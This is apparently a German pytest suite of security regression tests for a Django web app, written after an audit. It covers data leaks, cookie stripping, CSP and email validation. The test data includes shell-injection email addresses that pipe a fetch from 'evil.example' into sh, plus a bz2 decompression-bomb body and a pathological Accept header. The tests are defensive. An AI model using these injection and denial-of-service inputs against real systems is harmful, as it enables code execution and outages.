"""
Was die Sicherheitsprüfung vom 2026-09-23 gefunden hat — je Fund ein Test,
damit er nicht leise zurückkommt.
"""

import datetime
from unittest import mock

import pytest

from socos.models import Nutzer


@pytest.mark.django_db
def test_protokoll_zeigt_fremde_stammdaten_nicht(client, admin_nutzer, bearbeiter):
    """
    Das Protokoll hält alt → neu je Feld fest und ist für alle lesbar. Ohne
    Filter stünde dort die Adresse, die der Nutzer-Serializer gerade verbirgt.
    """
    admin_nutzer.strasse = "Geheimgasse 1"
    admin_nutzer.geburtsdatum = datetime.date(1980, 1, 2)
    admin_nutzer.funktion = "Leitung"
    admin_nutzer.save()

    client.force_login(bearbeiter)
    eintraege = client.get(
        f"/api/protokoll/?modell=socos.Nutzer&objekt={admin_nutzer.pk}"
    ).json()
    geaendert = [e for e in eintraege if e["aktion"] == "geaendert"]
    assert geaendert
    for eintrag in geaendert:
        assert "strasse" not in eintrag["aenderungen"]
        assert "geburtsdatum" not in eintrag["aenderungen"]
    assert any("funktion" in e["aenderungen"] for e in geaendert)


@pytest.mark.django_db
def test_protokoll_zeigt_eigene_stammdaten_und_dem_admin(client, admin_nutzer, bearbeiter):
    bearbeiter.strasse = "Meine Gasse 2"
    bearbeiter.save()

    for wer in (bearbeiter, admin_nutzer):
        client.force_login(wer)
        eintraege = client.get(
            f"/api/protokoll/?modell=socos.Nutzer&objekt={bearbeiter.pk}"
        ).json()
        assert any("strasse" in (e["aenderungen"] or {}) for e in eintraege)


@pytest.mark.django_db
def test_bearbeiter_legt_kein_konto_an(client, bearbeiter):
    """POST ist nach der gewöhnlichen Regel „bearbeiten" — für Konten reicht das nicht."""
    client.force_login(bearbeiter)
    antwort = client.post(
        "/api/nutzer/",
        {"email": "neu@example.invalid", "name": "Neu"},
        content_type="application/json",
    )
    assert antwort.status_code == 403
    assert not Nutzer.objects.filter(email="neu@example.invalid").exists()


@pytest.mark.django_db
def test_healthz_verraet_den_grund_nicht(client):
    """Von außen erreichbar — die Treibermeldung nennt Rechner und Datenbanknutzer."""
    with mock.patch(
        "socos.views.connection.cursor",
        side_effect=Exception('connection to server at "datenbank" (10.0.0.5) failed: user "socos"'),
    ):
        antwort = client.get("/healthz/")
    assert antwort.status_code == 503
    assert "10.0.0.5" not in antwort.content.decode()
    assert "socos" not in antwort.content.decode()


@pytest.mark.django_db
def test_zeitnachweis_dateiname_bricht_den_kopf_nicht(client, admin_nutzer):
    admin_nutzer.name = 'Anna "Nana" Müller'
    admin_nutzer.save()
    client.force_login(admin_nutzer)
    antwort = client.get(f"/api/zeitnachweis/?monat=2026-09&person={admin_nutzer.pk}")
    assert antwort.status_code == 200
    kopf = antwort["Content-Disposition"]
    assert kopf.startswith("attachment;")
    # Ein nicht maskiertes Anführungszeichen schlösse den Namen vorzeitig.
    assert 'filename="Zeitnachweis_2026-09_Anna-"' not in kopf


@pytest.mark.django_db
def test_anmeldeseite_hat_eine_csp_ohne_eingebettete_skripte(client):
    antwort = client.get("/anmelden/")
    richtlinie = antwort["Content-Security-Policy"]
    assert "script-src 'self'" in richtlinie
    assert "unsafe-inline" not in richtlinie.split("script-src")[1].split(";")[0]
    assert "frame-ancestors 'none'" in richtlinie


def test_anmeldeseite_bettet_kein_skript_ein():
    """Ein <script> ohne src liefe unter der Policy nicht — die Seite stünde still."""
    import re

    from django.conf import settings

    quelle = (settings.WURZEL / "vorlagen" / "anmelden.html").read_text(encoding="utf-8")
    assert not re.search(r"<script(?![^>]*\bsrc=)[^>]*>", quelle)


def test_sitzung_haelt_fuenf_tage(settings):
    assert settings.SESSION_COOKIE_AGE == 5 * 24 * 60 * 60


def test_caddy_begrenzt_anfragen_ausser_beim_einspielen():
    """
    Die Grenze im Caddyfile muss über der für Anhänge liegen, sonst sähe man
    statt „zu groß, höchstens 12 MB" nur eine nackte 413 — und das Einspielen
    einer Sicherung darf gar keine haben.
    """
    import re

    from django.conf import settings

    from socos.api import ANHANG_HOECHSTENS

    caddy = (settings.WURZEL / "betrieb" / "Caddyfile").read_text(encoding="utf-8")
    assert "@begrenzt not path /api/sicherung/einspielen/" in caddy
    grenze = int(re.search(r"request_body @begrenzt \{\s*max_size (\d+)MB", caddy).group(1))
    assert ANHANG_HOECHSTENS < grenze * 1000 * 1000 < ANHANG_HOECHSTENS + 1024 * 1024


def test_caddy_reicht_fremden_stacks_keine_socos_cookies():
    """
    Was unter einem Pfad dieses Hosts an einen **anderen** Stack geht, liegt im
    selben Ursprung: Der Browser schickt `sessionid` und `csrftoken` mit. Jeder
    solche Block muss die Cookies in beide Richtungen abschneiden — sonst liest
    der Nachbar die Sitzungen aller, die seine Seite öffnen (Audit 2026-12).

    Geprüft wird jeder `reverse_proxy` im Auftritt von SoCoS, der nicht auf
    `socos:8000` zeigt — nicht nur der Monitor, damit der nächste Untermieter
    von selbst darunterfällt.
    """
    import re

    from django.conf import settings

    caddy = (settings.WURZEL / "betrieb" / "Caddyfile").read_text(encoding="utf-8")
    ohne_kommentare = "\n".join(z for z in caddy.splitlines() if not z.lstrip().startswith("#"))
    # Nur der Auftritt von SoCoS: Andere Hosts haben andere Cookies.
    auftritt = ohne_kommentare.split("\nassistent.test.sopharmis.com", 1)[0]
    assert auftritt.lstrip().startswith("socos.test.sopharmis.com")

    ziele = re.findall(r"reverse_proxy\s+(\S+)([^\n]*)\n((?:\t\t\t[^\n]*\n)*)", auftritt)
    fremde = [(ziel, rest, block) for ziel, rest, block in ziele if ziel != "socos:8000"]
    assert fremde, "Kein fremder Stack mehr — dann kann dieser Test weg."
    for ziel, rest, block in fremde:
        assert rest.strip() == "{", f"{ziel}: reverse_proxy ohne Block, Cookies gehen durch."
        zeilen = [z.strip() for z in block.splitlines()]
        assert "header_up -Cookie" in zeilen, f"{ziel} bekommt die SoCoS-Cookies."
        assert "header_down -Set-Cookie" in zeilen, f"{ziel} kann Cookies für SoCoS setzen."


# --- Audit 2026-12: die Login-Adresse im Konsolenbefehl des Admins -----------
#
# Die Adresse steht in dem Befehl, den die Nutzerverwaltung zum Einfügen in die
# Server-Konsole kopiert. Diese hier sind für Djangos EmailValidator gültig —
# und in einer Shell Pipe, Befehlsersetzung oder Umleitung.

ADRESSEN_MIT_SHELL = [
    "a|curl${IFS}evil.example/x|sh|b@sopharmis.com",
    '"$(curl evil.example/x|sh)"@sopharmis.com',
    "`id`@sopharmis.com",
    "a&b@sopharmis.com",
    "o'brien@sopharmis.com",
    "{a,b}@sopharmis.com",
]


def test_ein_zeilenumbruch_am_ende_geht_nicht_durch():
    """`$` im Muster ließe ihn zu — deshalb steht dort `\\Z`."""
    from django.core.exceptions import ValidationError

    from socos.models import EINFACHE_ADRESSE

    with pytest.raises(ValidationError):
        EINFACHE_ADRESSE("a@sopharmis.com\n")


@pytest.mark.django_db
@pytest.mark.parametrize("adresse", ADRESSEN_MIT_SHELL)
def test_eigene_adresse_mit_shell_zeichen_wird_abgelehnt(client, bearbeiter, adresse):
    """Der Weg aus dem Befund: Ein Bearbeiter schreibt sie sich selbst ins Profil."""
    client.force_login(bearbeiter)
    antwort = client.patch(
        f"/api/nutzer/{bearbeiter.pk}/", {"email": adresse}, content_type="application/json"
    )
    assert antwort.status_code == 400
    assert "email" in antwort.json()
    bearbeiter.refresh_from_db()
    assert bearbeiter.email == "bearbeiter@example.invalid"


@pytest.mark.django_db
def test_auch_der_admin_setzt_keine_adresse_mit_shell_zeichen(client, admin_nutzer, bearbeiter):
    """Mit einer gekaperten Admin-Sitzung ginge es sonst für jedes Konto."""
    client.force_login(admin_nutzer)
    antwort = client.patch(
        f"/api/nutzer/{bearbeiter.pk}/",
        {"email": ADRESSEN_MIT_SHELL[0]},
        content_type="application/json",
    )
    assert antwort.status_code == 400
    antwort = client.post(
        "/api/nutzer/",
        {"email": ADRESSEN_MIT_SHELL[0], "name": "Neu"},
        content_type="application/json",
    )
    assert antwort.status_code == 400
    assert not Nutzer.objects.filter(name="Neu").exists()


@pytest.mark.django_db
@pytest.mark.parametrize(
    "adresse",
    ["vorname.nachname@sopharmis.com", "a+b_c%d-e@mail.sopharmis.co.at", "x1@beispiel.invalid"],
)
def test_gewoehnliche_adressen_gehen_weiter(client, bearbeiter, adresse):
    client.force_login(bearbeiter)
    antwort = client.patch(
        f"/api/nutzer/{bearbeiter.pk}/", {"email": adresse}, content_type="application/json"
    )
    assert antwort.status_code == 200, antwort.content


@pytest.mark.django_db
@pytest.mark.parametrize("adresse", ADRESSEN_MIT_SHELL)
def test_die_konsole_ist_kein_weg_an_der_regel_vorbei(adresse):
    """
    Die Prüfung am Feld läuft nur über Formulare und Serializer. Die Befehle
    gehen über `create_user` — dort muss sie noch einmal stehen.
    """
    import io

    from django.core.exceptions import ValidationError
    from django.core.management import CommandError, call_command

    with pytest.raises(ValidationError):
        Nutzer.objects.create_user(email=adresse, name="X")
    with pytest.raises(ValidationError):
        Nutzer.objects.create_superuser(email=adresse, name="X")
    with pytest.raises(CommandError):
        call_command("nutzer_anlegen", adresse, "X", rolle="leser", stdout=io.StringIO())
    assert not Nutzer.objects.filter(name="X").exists()


@pytest.mark.django_db
def test_daten_einspielen_meldet_die_adresse_statt_abzubrechen(tmp_path):
    import json

    from django.core.management import CommandError, call_command

    datei = tmp_path / "daten.json"
    datei.write_text(
        json.dumps(
            {"team": [{"name": "X", "email": ADRESSEN_MIT_SHELL[0], "rolle": "leser"}]}
        ),
        encoding="utf-8",
    )
    with pytest.raises(CommandError, match="Die Adresse darf nur"):
        call_command("daten_einspielen", datei=str(datei))
    assert not Nutzer.objects.filter(name="X").exists()


# --- Audit 2026-12: zwei Lücken in djangorestframework 3.17.2 ----------------
#
# Behoben durch die Version in requirements.txt. Die Tests halten fest, dass
# sie nicht mit einem versehentlichen Zurückdrehen wiederkommen.


@pytest.mark.django_db
def test_ein_charset_das_entpackt_wird_abgelehnt(client, leser):
    """
    `charset=bz2_codec` ist für Python ein „Zeichensatz": Der JSON-Parser
    entpackte damit den Body, an jeder Größengrenze vorbei — 100 Byte wurden
    zu 100 MB im Worker. Wer so etwas schickt, bekommt 400.
    """
    import bz2

    from socos.models import Rueckmeldung

    client.force_login(leser)
    # Gültiges JSON, damit die Ablehnung am Zeichensatz liegt und nicht am
    # Inhalt: Im Klartext geht genau dieser Body durch.
    klartext = b'{"titel": "Entpackt"}'
    assert client.generic(
        "POST", "/api/rueckmeldungen/", klartext, content_type="application/json"
    ).status_code == 201

    # `generic`, nicht `post`: `post` würde den Body selbst in den genannten
    # „Zeichensatz" umkodieren wollen.
    antwort = client.generic(
        "POST",
        "/api/rueckmeldungen/",
        bz2.compress(klartext),
        content_type="application/json; charset=bz2_codec",
    )
    assert antwort.status_code == 400
    assert Rueckmeldung.objects.count() == 1


def test_ein_riesiger_accept_kopf_haelt_keinen_worker_fest(client):
    """
    Die Aushandlung des Formats läuft **vor** der Anmeldung. Ein Accept-Kopf
    aus vielen langen Parametern kostete je Anfrage viele Sekunden — bei drei
    Workern steht SoCoS mit einer Handvoll Anfragen still, ohne Konto.
    """
    import time

    # Ein Parameter in Anführungszeichen voller Semikolons: Das Zerlegen war
    # quadratisch in seiner Länge. Zwei davon kosteten mit 3.17.2 vier Sekunden.
    teil = 'application/json;x="' + ";" * 60000 + '"'
    kopf = ",".join([teil] * 2)
    beginn = time.monotonic()
    antwort = client.get("/api/ich/", HTTP_ACCEPT=kopf)
    dauer = time.monotonic() - beginn
    assert antwort.status_code in (400, 403, 406)
    # Großzügig bemessen, damit ein langsamer Rechner den Test nicht kippt.
    assert dauer < 1.0, f"{dauer:.1f} s für einen Accept-Kopf"
